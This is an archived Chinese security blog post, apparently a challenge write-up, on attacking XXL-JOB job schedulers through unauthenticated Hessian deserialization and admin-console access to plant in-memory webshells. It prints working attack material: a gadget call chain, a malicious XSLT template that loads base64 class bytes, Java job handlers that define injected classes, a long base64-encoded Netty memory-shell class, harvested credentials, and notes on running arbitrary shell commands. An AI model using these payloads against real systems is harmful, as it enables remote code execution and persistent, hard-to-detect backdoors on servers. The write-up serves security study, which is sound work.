---
title: XXL-JOB攻防 & 内存马
author: KaGty1
blog_name: KaGty1 's Personal Blog
blog_url: https://kagty1.github.io/
source_url: https://kagty1.github.io/2025/12/20/XXL-JOB
published_at: '2025-12-20'
archived_at: '2027-01-01'
category: 01-web-security
tags: []
summary: 通过报错信息，判断为未授权hessian反序列化漏洞 ‍ ​limit=false未做鉴权 ‍ 确定反序列化器 为hessian反序列化 ‍ 利用MemShellParty注入hession内存马即可 ‍ ‍ 读XXL-JOB配置文件获取管理员密码
  ‍ 利用eval "<shell command>"，会将命令执行结果...
license: 版权归原作者所有
content_hash: sha256:0df04d9ac79ee8784371f17105d4b7770641c15dd0385b5abdcf990621f76850
---

> **原文标题**：XXL-JOB攻防 & 内存马
> **作者 / 博客**：KaGty1（[KaGty1 's Personal Blog](https://kagty1.github.io/)）
> **原文链接**：<https://kagty1.github.io/2025/12/20/XXL-JOB>
> **发布日期**：2025-12-20 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# XXL-JOB 内存马攻防

### Challenge 01

通过报错信息，判断为未授权`hessian`反序列化漏洞

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222105749-awb0nrq.png)

‍

#### Code Audit

​`limit=false`未做鉴权

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222105918-gihvw68.png)

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222105933-6gbo0x0.png)

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222110005-b1ngtmm.png)

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222110039-7wgsrsb.png)

‍

确定反序列化器

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222110855-vs039gc.png)

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222110902-rnrv4d0.png)

为`hessian`反序列化

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222111033-4rwz82x.png)

‍

利用`MemShellParty`注入`hession`内存马即可

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222111646-h3w829b.png)

‍

#### 调度后台内存马注入

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222111703-mxdkswk.png)

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222111809-rfxnhrj.png)

‍

读`XXL-JOB`配置文件获取管理员密码

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222112743-wzyqvmc.png)

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222112844-hqvg91t.png)

#### 执行器

‍

##### 执行任意Shell命令

利用`eval "<shell command>"`，会将命令执行结果输出至日志中

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222154501-1tclt0g.png)

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222154516-jgznxir.png)

‍

##### 后台内存马注入

应该是注入`Jetty`内存马

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222150959-3vyc371.png)

‍

```java
import com.xxl.job.core.biz.model.ReturnT;
import com.xxl.job.core.handler.IJobHandler;

import java.util.Base64;

public class DemoGlueJobHandler extends IJobHandler {

    public static class Definder extends ClassLoader {
        public Definder() {
            super(Thread.currentThread().getContextClassLoader());
        }

        public Class<?> defineClass(byte[] bytes) {
            return defineClass(null, bytes, 0, bytes.length);
        }
    }

    public void execute() throws Exception {
        execute(null);
    }

    public ReturnT<String> execute(String param) throws Exception {
        String base64Str = "...";
        String className = "org.apache.collections.coyote.deserialization.std.TokenBufferDeserializer0b11618e92234a6589498dc61826db43";
        try {
            Class.forName(className);
        } catch (ClassNotFoundException e) {
            try {
                new Definder().defineClass(Base64.getDecoder().decode(base64Str)).newInstance();
            } catch (Throwable ee) {
                ee.printStackTrace();
            }
        }
        return ReturnT.SUCCESS;
    }
}
```

写文件成功

‍

##### 执行器 hessian 反序列化内存马注入

​`XXL-JOB`中 - 调度中心(客户端) 和 执行器(服务端) 中，利用`hessian`来实现`RPC`调用

首先尝试注入回显马，参考`Challenge 02`，低版本未引入黑名单的的`hessian`，直接打`JDK`原生+`JavaWrapper`链即可

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222181515-zhmq3nd.png)

这个`Jetty`内存马需要定制化注入，过后再研究

‍

‍

### Challenge 02

#### Code Audit

这里`xxl-job`版本为`2.0.2`，对应代码中的`hessian`版本为`4.0.60`​

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222171436-4uh0kth.png)

使用的是`hessian2`​

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222171546-gvben9a.png)

‍

黑名单在`4.0.63`才引入，所以可以直接打`hessian JDK`原生利用链，调用任意类的静态方法，之前在`CTF`中遇到过

```java
createValue:73, SwingLazyValue (sun.swing)
getFromHashtable:216, UIDefaults (javax.swing)
get:161, UIDefaults (javax.swing)
toString:253, MimeTypeParameterList (javax.activation)
valueOf:2994, String (java.lang)
append:131, StringBuilder (java.lang)
expect:2880, Hessian2Input (com.caucho.hessian.io)
readString:1398, Hessian2Input (com.caucho.hessian.io)
readObjectDefinition:2180, Hessian2Input (com.caucho.hessian.io)
readObject:2122, Hessian2Input (com.caucho.hessian.io)
ser:26, hessianDes (myClassLoader)
main:40, hessianDes (myClassLoader)
```

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222171922-1sg3h6j.png)

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222171901-wvhhj6o.png)

‍

##### Chains01 - JavaWrapper#_main

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222172732-e1qiu8m.png)

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222172252-e5ykbou.png)

​`Java-Chains`已经集成此链

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222172506-8hg9mhv.png)

‍

##### Chains02 - com.sun.org.apache.xalan.internal.xslt.Process#_main

​`com.sun.org.apache.xalan.internal.xslt.Process`在`java 9+`被移除

​`xslt`模版注入，先写入一个恶意的`.xslt`文件，然后利用`com.sun.org.apache.xalan.internal.xslt.Process#_main`调用即可执行恶意命令&注入内存马

```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
                xmlns:b64="http://xml.apache.org/xalan/java/sun.misc.BASE64Decoder"
                xmlns:ob="http://xml.apache.org/xalan/java/java.lang.Object"
                xmlns:th="http://xml.apache.org/xalan/java/java.lang.Thread"
                xmlns:ru="http://xml.apache.org/xalan/java/org.springframework.cglib.core.ReflectUtils"
>
    <xsl:template match="/">
        <xsl:variable name="bs" select="b64:decodeBuffer(b64:new(),'<base64 data>')"/>
        <xsl:variable name="cl" select="th:getContextClassLoader(th:currentThread())"/>
        <xsl:variable name="rce" select="ru:defineClass('<恶意类类名>',$bs,$cl)"/>
        <xsl:value-of select="$rce"/>
    </xsl:template>
</xsl:stylesheet>
```

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222175533-cby1m37.png)

‍

同上`Java-Chains`中也集成了此链，同时给出了两种不同的利用方式

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222180455-zhcazwm.png)

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222180743-74m15vb.png)

‍

‍

#### 调度后台内存马注入

​`hessian JDK`原生`JavaWrapper`链注入内存马

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222172809-i4ox46l.png)

​`xslt`链注入内存马

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222180420-k0uyzjr.png)

‍

​`xslt2`链注入内存马

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251222180825-6v4o59a.png)

‍

#### 执行器内存马注入

拿配置文件，调度后台密码为`UP7di7YLnPkvw89QID`​

可以直接进后台执行`Java`代码打`Netty`内存马，具体原理见文章最后对`XXL-JOB & Netty`内存马的分析

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224131637-3zwl0mi.png)

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224131957-4v32e9g.png)

将`NettyThreadHandler#channelRead`中的逻辑更换为哥斯拉/冰蝎即可​​

‍

‍

‍

### Challenge 03

#### 执行器内存马注入

弱口令 `admin : 123456`​

##### 后台定时任务直接实例化恶意类注入Netty内存马

因为从`xxl-job 2.3.0`开始取消了`execute`方法的出入参数设计，而`MemshellParty`中给的`execute()`方法中依然有参数，所以需要修改`payload`​

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251223163042-1unc8td.png)

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251223162943-agr9xf7.png)

```java
package com.xxl.job.service.handler;

import com.xxl.job.core.context.XxlJobHelper;
import com.xxl.job.core.handler.IJobHandler;

public class DemoGlueJobHandler extends IJobHandler {

	@Override
	public void execute() throws Exception {
		String base64Str = "yv66vgAAADQBoQEAKmNvbS9mYXN0ZXJ4bWwvamFja3Nvbi95VGpZTi9FbmNyeXB0aW9uVXRpbAcAAQEATkxpby9uZXR0eS9jaGFubmVsL0NoYW5uZWxJbml0aWFsaXplcjxMaW8vbmV0dHkvY2hhbm5lbC9zb2NrZXQvU29ja2V0Q2hhbm5lbDs+OwEAI2lvL25ldHR5L2NoYW5uZWwvQ2hhbm5lbEluaXRpYWxpemVyBwAEAQA6Y29tL3h4bC9qb2IvY29yZS9zZXJ2ZXIvRW1iZWRTZXJ2ZXIkRW1iZWRIdHRwU2VydmVySGFuZGxlcgcABgEAI2NvbS94eGwvam9iL2NvcmUvc2VydmVyL0VtYmVkU2VydmVyBwAIAQAWRW1iZWRIdHRwU2VydmVySGFuZGxlcgEAJWphdmEvbGFuZy9pbnZva2UvTWV0aG9kSGFuZGxlcyRMb29rdXAHAAsBAB5qYXZhL2xhbmcvaW52b2tlL01ldGhvZEhhbmRsZXMHAA0BAAZMb29rdXABAANtc2cBABJMamF2YS9sYW5nL1N0cmluZzsBAAJvawEAAVoBAAxoYW5kbGVyQ2xhc3MBABFMamF2YS9sYW5nL0NsYXNzOwEAFExqYXZhL2xhbmcvQ2xhc3M8Kj47AQAMZ2V0Q2xhc3NOYW1lAQAUKClMamF2YS9sYW5nL1N0cmluZzsBADZvcmcuYXBhY2hlLmh0dHAud2ViLmhhbmRsZXJzLmp4WFpRLkNoZWNrZXJOZXR0eUhhbmRsZXIIABkBAA9nZXRCYXNlNjRTdHJpbmcBABNqYXZhL2lvL0lPRXhjZXB0aW9uBwAcARJgSDRzSUFBQUFBQUFBLzUxWUNYd1QxNW4vZjdic2tXUngyVGxRQWtuSVFXVFpSZ1lNQmhzSVBvTkJQb0p0SEVOYUdFdGpXeUJHaWpRQ25FM1NKbTBUbXJacFN1a0JYZmJxN21hM0ozRWIyWlEyVGJyZHBOdnVmZCs3M1N0NzM1dmRkTGV3L3pjek5ySXRnMXQrUmpQdnZlOTYzLzNOdDY5ODVSVUFEZklwd2RaVVppeWlwL1hZdUJFWnQ2eDA1S1F4RWhuWHpYalN5R1FqUjA4OWZQQ2hTTnU0RVR0bVpIb015NXJZNHh4cEVNRjlpVlRFVkp1UkdERk1JMGxJKzltZVN5ZU5VN09ncFlKd2RERllGK3JlL25FOW80OGtqV1pCYUttd0dzb0ZkOTRBV29OWDRKMUJFWlFlTXlZRWxkR2orZ2s5a3RUTnNVaS9sVW1ZWTJTOGN2dVcwYzJiWTQzMWphTU45ZldiTmhwZUxCTjQwbm8yU3hKNzkzVk03TTN0Yi9GaUpha2NqMjhSM05XNXJYMXI1NmJ0RFEwZG16cmJ0blMwdDI2c2IyemQxdDYrWlZ0NzU5YU96Z1l2cWdUK2NVT1BVMy82Y2JMM0QyYU5URjNMbUdGYVh0d2lxSEFPRCtqSkhFKzkwZkdSdnNmUzR3TmVCSG1XTVI3TkdWbXJOUldueU1FRklyZm1Fa25pVW5MTmhSUlVYOU8wYThaSUxCVTNZbzUxOS9CbnZ3T3FzTkw2UkRLbHh3V3JDbWkzSlhsZm50NDBmMjlIZUJlM3kzY2t6SVMxaXlvSVZSOEk0RzdjNDRjSDl3cHVYVVE4RGV2OXVCLzNCbkE3MXZoUWdtcmV6TFhWZmtOeDN4bTZrWHUwcFV6TE9HVTFGNGpVTzNMVWlGbk4xUWNFVmRkMk8wN0ZqTFNWU0prYTZ1WWNESXhuVWljZHA0a0k3bCtpa2pSc0RHQXQ3bEJpYjZiQ0hHUFJHMnBDTjFiMEhnZTRPWUF0MkZxQlRXZ000R1lFRkszdFN4REJSZGRBcFplT0diVHQrdEJDcjYxZXVCWEFUdXp5WXdjZUNHQzF3NitGemowZlRrTWJIUzVHemVvSmsxZTZ2WkE2MVovcFZ6b3dZMFp6OWNFQU90RHBSenNlcEJSTHM1V0dMc0dLMFVUR2FDdTA5WTVRRVJzdTFmd0I3RU8wQW52UnZRVDkyVWdtNWVpbDRXTE9RdDJ5Z050SWJuU1VpSzBUbHRHYUd5WDVoN0MvQW4zb1o3VE5BdVdzaEMxUEptdFlnM3pYTUNnb0d4em9QTHhOY0p0ekc1UFFNUWRrQnBUVWh2Q3dEd2N3ek5oWWhLV0dRN1NCbFhJc0l0Z1FXcHhlVVV1L0ErLzA0eEVjWmx6cTZiUmhVc04xUy9LU21kd1JnSTRSRlo4eE92WDFWQnJWczlZY3RSb0JySEM4aTRLWEp3MXp6QnEzczBKWEFBa2NWZDV5VE9ETDVrYXk3dTF1RG5VVnZjUnhtRXFDbEtQV3VtMWVQRG9UdXhRbk1yZy8ybTRvU1poSzZLZmxjWHNoMkZia29rc01rQnhPK0dIaHBKTFBzS0t1N0I3S3g1UTJnY2VVT0Q4aUNJem9XV05yUTd2TDhKWmltajNVR3NBVGVOSlBQYnhMSUtmb2JLRkRyUWZ0L2Fmd3ROcC9Ud0IzNGk2bHFmZFJDUmxqTkVtdlo0NXFOMFlUcG1IblZxV2NRNjNWQzlKd0FNL2l0S0x4ZmdHOCtBQ0Z6TnBXL3FGeTVvek12T1NIOEx3aSsyRkJ5YUZXRFI5aHJNN2pyZUdqVE5TbWNiTEx6Rm82OHdCTFFxaDZZZlFHOERGODNJK3orSVJnclgxS3daUi90MlF5K2tSdnprcm5MREkyOU9NYXp2bHhYdFdLbGZPcGFQaFJXcFlKUjAvYXVpaVNKSmlFZmd3LzdzY0YvTVI4U1FyQzRhY1V3S2NEcUhSYzgyZVUxYm9XYzdzWGxaUCtIRzlwcFdZRlZtNWdHKzh6K0t5UzluT3pidEJoenJqQlhFdk5FdndDdnFoMGVsRlJUU2tYK2pTMXlzemRrY21rTXQxR05xdVBFYjI2OEhLelphbTRuMzRaTHl1S2VjSHFZdTZoS25JWm5ILzE1SlhObVJ1T0o3S3hEWU5tVmg5bCszS1ozamlhY2x1UCsyNlFHR1k4N210NFJabno2d3dPYTl5WUlmVWFyY2E3TUJhU2VzYUlkeWFNNUJLU2pldnNFUnVjdEg4QjMxUzBmM0ZPdXpBSFNNTWJnbVdNeXBaWWpDcEwyRTJiSjNSUU9lMHY0ZHQrZkF2Zm1WY0taOHRJRWQvY2lWOVJLTC9LeTFENjdsUThsK1JsZnQxZEd0WjRpcmZZWGVRV2h4Wm9wdGk5SEFyazg1djRMWFd4MzJZNkoyRTNwcXRDeGZUN3UvZzk1YVMvei9OREMwWFc4SWUwOW1LY05Qd3g0eVJobmtnZG8xcTJGOUZDRVpKRkZmT24rRE0vL2dSL3p1WXZaZS9aMnU4ZEhhWHF2ZmdMY2pudUt1dXZCTXV2RVlpbVZPdndOMVJna205dTM4cXN2emVBdjhYZitmRW0vdDd4K2hZejNtOVlEajh2L3BGR0hCanU2d2pnbjFVcWZCUC9RdGM4b2JCN1I1V2k5aFlLcVhoUXhIL0R2eXQ2L3pIakxHNHhzUFVZVGVsMlFmZ3ZobWZob1liL25wTmVHR0RzT3pTOFRhZUs1VElabGk1bmEzNE9jWGJKOVgveGYzNThEOTluR2xLV2RMSm9BVS8yQmd2TjZod1IreXBiZkh4UFJNVzVhd3BYc3VaRmNPd3VXa3I5ZUVzODVGa1VTQk5PT2hYeGEvWENLNXhxVmwyRDdhS1VZd3JPNzVNS3BkdFZCYkhxdUU1QWx0aytLc3VWM2I5ako4YkNlN2drbE41bGxWOHFwSkoyYmVubzk4cE5ialUrRllsbEp0SldLdEtXU0k4clptcCtJWjlyQmFKNjBYUXdEN2M1SUtzbDZKZGI1VGFPY0hNQXNtbTJIUDFHTEdOWSs0eUpmcTQwV1JOQWhaM1E1UTRud0ZTNnpnYmtMcFdqMjJVZFBZVDVzWGlsdTF2dThjdGFZZFh4cU1sRmdYWTVrRm1ESHBGZ0FTVWZCU3JyNVg0bFVvaXVHVTkxSmt3OXlUQlFpWmYxUU1KU293NXJYZmZhb1ByQ0RhMTJaZkRLQnBwZFpYcTdSR1M4d215ODNMQVhBMjV6NTVWTlZQbHNobTV0NmUrWUtTbUViMURWejE1NFphdER5KzE1dk1KK0tMY1FkZmFZNDBIQWFZbGE3ZDdTS3pzRm02L1h5ckh2MEhOSnF6T1hURHF6VGphZE1yT0dKZzhzb2EwK3dKbEV6VmZDbWNLN1oyQ2c3L0RHd3h1WE1uZTZpTFI4bTdUN3BGVTYyTy9lZUE1elpPdTNkQ3VYMVlUelIwbnZQa0g5RXNiY1FreHk3Wks5UHRralJGNjNvTWNta0JuWE0zRzMxeWFqYnAvMHFNNTk5ZnpPZmRCTXAxSkpJNjVKSHhVZlM2VVRSdHhSdktCNzBSSHFlbTM5b3VPSTdKZCt2endrQTRKY2FNbjYvVUUxc3loL0ozZ08rR1czREFscXIwZDJvU3NOVjhoQk5GSkQ3cnhRTnpDUnBtOC93dXlwOG1ra25lVFUyWHlYcTQyZFR0OHY3MlRLeWFwUnQvZjZ2ZjNDd2ZGR003Z2NFWjB6c1l6Y1lNeTVocVNhSmpvQ0M4WHl0dDZlZ1k2ZWdjUFJqcDRIQi9ad2lJek9uUTVic3JGRVlxWnBrMUVaODRraDQwb0RuQ1NYcWJxaVdqdzNaeDFUczlFand0UXllQU4zK2VHdmFxcXJwdFRjNjR3RWdqV2h4YWRzb2p3cUdjN1ZraTEwK0hsUW1qQUxMVHZKaEdtd3RIY21jMW1PVEEwLzBEamZtYk55R1lQc1RzcXBDamtoRTlmNW11REFSaE5aZW8rcU5Sekh5dHFpdmYzTUdvdVBQbk9SeU9nSmVkSW5qd3Nuc3p1dWo2UEpVeXhtZWp3K2d5ellINXBuNWxqS2RGdUl5SU1LSkJHYngyOEpOMytQdkxkQ25wYjN6UXk0Uk9pajM4eE1TUEtzYWkraU0wZUYwNU1iaisvM3kybDVqaTFXMmtIVFk4Y0dNcm9xdnF1djRSV1F0QXZiQitWRGZrNEl6NnVCaGtOSldTeVp5aG9CK1FqdVVkVE8wSzRNVTFYRUxiZWg4L1VueGt4ZHljeXkyV2FQUGN0c1h0MTZlc0Q1a09xZi9kWkdyd2wwOFpZWnV6VXh1QXp1ejVsVzRyaHhJR0UzOEMybW1XS3lVYUJZeDNuR0F6WE0rbFZOaDhoWnJrcXduT3NWQmV0VlhGY1dyRy9pK3VhQzlhMWNyeTVZMzBibzI3SEdmbCtMTy9qMHE2bWI1eCt6OTlhUm82alBsZHo1T0hmV29KUnJZR1Y0Q3ZlRkwrUCs0U21FWGtiNEpYdWFZcFpBTGRzTlFzcG5VVTVKSVEvVnZvWk41OUFZcm4wVm0xNUdRL2pMYUxpRWJZS2V1a2swNWJHN3lSUDB2STdsUWM4a1d2UFljeDZCbXRwTDZDbkIwRXRFN1RzbnE0aloxek9McCtCZHpMSmdtY0lzVzRoWmR3bk0vNU00bU1lUnBuTGlob1BsZWNTSDZsN0Q2RGxNcVkxSmpPZVI5QnpKSTEyWm1jYXBKazN0bHVieGVEaW9UZVBkZkh0dmszY1N6N3lCVzhKQmJ4N1BmUW5QaEdzcVB6aUZGMTdFRVI3azhja20zMldjcHc0KzFlUVArb0wrUEg1eWlFK3Y4OHpqcDRmQ05hNlNKdkd6cFN0WDV2SHpGQ09zSUQvdklZTnB2TVExejlUUkpGL3orSkpOdjZwSkMyckVwaXhUbU9MV1M3TjNvNXJQc3ZWcFJEMk44Z21xZlRmODM4Y21EVHMwdEw4Tjd4WFVhK2h6bGx6b2ZOaC9aOTdHSTYwYTZsZmdLalNVYWlqUnNGZmpUQVg1SktsNFNIY0QveitMMHlpMVRmZzh3WlFKOTBtMzlOeUVTNDBlYVNxdi9PbzBYbFhDVlg0amo5ZWJ2RUV2Ny9ITFFhL2s4V3ZkbFdjcmY2UDBhemlieCsrRTgvZ0RlUlYvbE1kM2V3cTJLeSs0bTAyK1drSlUvcVdIKzhPbGxkL3E1eUdWNksvbHhnVnVuSzM4YTlMbjduZGZ4WnQ1L0VPang0Yi9wM0lIL2tML01MM2dYL3VIeS9pcVVNdUQ1YlhsTnFyaXpOTmJQTlA0VDU0SGZZckkwSXNvYTlJdTQ2MWhDdkkvMDdpU2w1SXA0VmFWOE0vblVqMmpxRXFBV09vM0x5dWMrOG5Lb0Rlb09kUnJDRkk2TFZXRXFYbEZQVzBKenpiNWd1V3ZZOTFpUXRUWk1nUjlGNm5nQUw2Sk4yYU5WNDNTcTF5VzIrWTRRM1B3ejZOeDFoQ2FTcTdnU1ExdmNhblI1ck5XY29Oem11OVA0V2tuNERER2dGTXBJbHdsTjAvTDdUMTFhODVCODd3SVQ5bGxXVHM4S1hmbTVXNGVUY2w5ZWFtdXE4bEwzVVVWc3JZUU5TaTVpcFh3T0VLSUpyZEMvVnhWREF2MlN2Z2pCYzdpVXg5dlhQYlBrWDBwbjBlckpFSVBxWktOcnNXRnp3dThmYlNHS3FtU3paNFpWZk9zeGpGMjJGRmkrOFZvbFd3aE1nT3J1OWFHYml5RXJwMEhiV2VpWnV4UWJtdGZveHp5dUViMUZFcjRCSjUwSlh6QmxUQTlJK0gyNGhJMnVUemJGMHA0aG45S3lCMXpoTnhWaUZDN0VNR1djeGNlS0pUelhYUGxMRkdmRmwwNWo3aUdITGdzdTJtM3prbUoxazVLNzdRTVRzbkRQWFdYNUJETG9MeWpTZzduSlRia3JDY2x3WmVqZ3J3Y3AxUG1KVDFVYzBuWUVuTDNzUklldi91U1BHTW5EOHdKOXhMMXNjek43VTlSTytWOGJwVnVONm4xWEpiVHczVlQ4b0h1bXRxOGZMZ3VMeTgwZVdwZmg4YlZSNE9laTAxbHM0dXlyNU5XQ1N0SXRlM1ROZlp6MXNPdllMMG1weldjWnlLNlNqQW4rZFJ6ejNieks3UVRjMDA5RlhET0xrSHN3YmpsWCsrVDg0NjZVQWI4UDVYVk1LQ0NIUUFBCAAeAQAGPGluaXQ+AQADKClWAQATamF2YS9sYW5nL1Rocm93YWJsZQcAIgwAIAAhCgAFACQMABIAEwkAAgAmAQAGaW5qZWN0DAAoACEKAAIAKQEAF2phdmEvbGFuZy9TdHJpbmdCdWlsZGVyBwArCgAsACQMABAAEQkAAgAuAQAGYXBwZW5kAQAtKExqYXZhL2xhbmcvU3RyaW5nOylMamF2YS9sYW5nL1N0cmluZ0J1aWxkZXI7DAAwADEKACwAMgEAC1svKl0gcmVhZHkKCAA0AQAIdG9TdHJpbmcMADYAGAoALAA3AQAHZmFpbGVkIAgAOQEAD2dldEVycm9yTWVzc2FnZQEAKShMamF2YS9sYW5nL1Rocm93YWJsZTspTGphdmEvbGFuZy9TdHJpbmc7DAA7ADwKAAIAPQEAAQoIAD8BABBqYXZhL2xhbmcvU3lzdGVtBwBBAQADb3V0AQAVTGphdmEvaW8vUHJpbnRTdHJlYW07DABDAEQJAEIARQEAC2luaXRDaGFubmVsAQAqKExpby9uZXR0eS9jaGFubmVsL3NvY2tldC9Tb2NrZXRDaGFubmVsOylWAQATamF2YS9sYW5nL0V4Y2VwdGlvbgcASQwAFAAVCQACAEsBAA9qYXZhL2xhbmcvQ2xhc3MHAE0BAAtuZXdJbnN0YW5jZQEAFCgpTGphdmEvbGFuZy9PYmplY3Q7DABPAFAKAE4AUQEAH2lvL25ldHR5L2NoYW5uZWwvQ2hhbm5lbEhhbmRsZXIHAFMBACVpby9uZXR0eS9jaGFubmVsL3NvY2tldC9Tb2NrZXRDaGFubmVsBwBVAQAIcGlwZWxpbmUBACQoKUxpby9uZXR0eS9jaGFubmVsL0NoYW5uZWxQaXBlbGluZTsMAFcAWAsAVgBZAQApaW8vbmV0dHkvaGFuZGxlci90aW1lb3V0L0lkbGVTdGF0ZUhhbmRsZXIHAFsFAAAAAAAAAFoBAB1qYXZhL3V0aWwvY29uY3VycmVudC9UaW1lVW5pdAcAXwEAB1NFQ09ORFMBAB9MamF2YS91dGlsL2NvbmN1cnJlbnQvVGltZVVuaXQ7DABhAGIJAGAAYwEAJShKSkpMamF2YS91dGlsL2NvbmN1cnJlbnQvVGltZVVuaXQ7KVYMACAAZQoAXABmAQAgaW8vbmV0dHkvY2hhbm5lbC9DaGFubmVsUGlwZWxpbmUHAGgBAAdhZGRMYXN0AQBGKFtMaW8vbmV0dHkvY2hhbm5lbC9DaGFubmVsSGFuZGxlcjspTGlvL25ldHR5L2NoYW5uZWwvQ2hhbm5lbFBpcGVsaW5lOwwAagBrCwBpAGwBACtpby9uZXR0eS9oYW5kbGVyL2NvZGVjL2h0dHAvSHR0cFNlcnZlckNvZGVjBwBuCgBvACQBADBpby9uZXR0eS9oYW5kbGVyL2NvZGVjL2h0dHAvSHR0cE9iamVjdEFnZ3JlZ2F0b3IHAHEDAFAAAAEABChJKVYMACAAdAoAcgB1AQApY29tL3h4bC9qb2IvY29yZS9iaXovaW1wbC9FeGVjdXRvckJpekltcGwHAHcKAHgAJAEAAAgAegEAJ2phdmEvdXRpbC9jb25jdXJyZW50L1RocmVhZFBvb2xFeGVjdXRvcgcAfAUAAAAAAAAAPAEAKGphdmEvdXRpbC9jb25jdXJyZW50L0xpbmtlZEJsb2NraW5nUXVldWUHAIAKAIEAdQEAKChMamF2YS9sYW5nL1J1bm5hYmxlOylMamF2YS9sYW5nL1RocmVhZDsQAIMBABRsYW1iZGEkaW5pdENoYW5uZWwkMAwAhQCDCgACAIYPBgCHAQAiamF2YS9sYW5nL2ludm9rZS9MYW1iZGFNZXRhZmFjdG9yeQcAiQEAC21ldGFmYWN0b3J5AQDMKExqYXZhL2xhbmcvaW52b2tlL01ldGhvZEhhbmRsZXMkTG9va3VwO0xqYXZhL2xhbmcvU3RyaW5nO0xqYXZhL2xhbmcvaW52b2tlL01ldGhvZFR5cGU7TGphdmEvbGFuZy9pbnZva2UvTWV0aG9kVHlwZTtMamF2YS9sYW5nL2ludm9rZS9NZXRob2RIYW5kbGU7TGphdmEvbGFuZy9pbnZva2UvTWV0aG9kVHlwZTspTGphdmEvbGFuZy9pbnZva2UvQ2FsbFNpdGU7DACLAIwKAIoAjQ8GAI4BAAluZXdUaHJlYWQBACYoKUxqYXZhL3V0aWwvY29uY3VycmVudC9UaHJlYWRGYWN0b3J5OwwAkACREgAAAJIBAEAoTGphdmEvbGFuZy9SdW5uYWJsZTtMamF2YS91dGlsL2NvbmN1cnJlbnQvVGhyZWFkUG9vbEV4ZWN1dG9yOylWEACUAQAUbGFtYmRhJGluaXRDaGFubmVsJDEMAJYAlAoAAgCXDwYAmAEAEXJlamVjdGVkRXhlY3V0aW9uAQAxKClMamF2YS91dGlsL2NvbmN1cnJlbnQvUmVqZWN0ZWRFeGVjdXRpb25IYW5kbGVyOwwAmgCbEgABAJwBAJwoSUlKTGphdmEvdXRpbC9jb25jdXJyZW50L1RpbWVVbml0O0xqYXZhL3V0aWwvY29uY3VycmVudC9CbG9ja2luZ1F1ZXVlO0xqYXZhL3V0aWwvY29uY3VycmVudC9UaHJlYWRGYWN0b3J5O0xqYXZhL3V0aWwvY29uY3VycmVudC9SZWplY3RlZEV4ZWN1dGlvbkhhbmRsZXI7KVYMACAAngoAfQCfAQBgKExjb20veHhsL2pvYi9jb3JlL2Jpei9FeGVjdXRvckJpejtMamF2YS9sYW5nL1N0cmluZztMamF2YS91dGlsL2NvbmN1cnJlbnQvVGhyZWFkUG9vbEV4ZWN1dG9yOylWDAAgAKEKAAcAogEADWdldFNoZWxsQ2xhc3MBACUoTGphdmEvbGFuZy9PYmplY3Q7KUxqYXZhL2xhbmcvQ2xhc3M7AQAoKExqYXZhL2xhbmcvT2JqZWN0OylMamF2YS9sYW5nL0NsYXNzPCo+OwEAEGphdmEvbGFuZy9PYmplY3QHAKcBAAhnZXRDbGFzcwEAEygpTGphdmEvbGFuZy9DbGFzczsMAKkAqgoAqACrAQAOZ2V0Q2xhc3NMb2FkZXIBABkoKUxqYXZhL2xhbmcvQ2xhc3NMb2FkZXI7DACtAK4KAE4ArwwAFwAYCgACALEBABVqYXZhL2xhbmcvQ2xhc3NMb2FkZXIHALMBAAlsb2FkQ2xhc3MBACUoTGphdmEvbGFuZy9TdHJpbmc7KUxqYXZhL2xhbmcvQ2xhc3M7DAC1ALYKALQAtwwAGwAYCgACALkBAAxkZWNvZGVCYXNlNjQBABYoTGphdmEvbGFuZy9TdHJpbmc7KVtCDAC7ALwKAAIAvQEADmd6aXBEZWNvbXByZXNzAQAGKFtCKVtCDAC/AMAKAAIAwQEAC2RlZmluZUNsYXNzCADDAQACW0IHAMUBABFqYXZhL2xhbmcvSW50ZWdlcgcAxwEABFRZUEUMAMkAFQkAyADKAQARZ2V0RGVjbGFyZWRNZXRob2QBAEAoTGphdmEvbGFuZy9TdHJpbmc7W0xqYXZhL2xhbmcvQ2xhc3M7K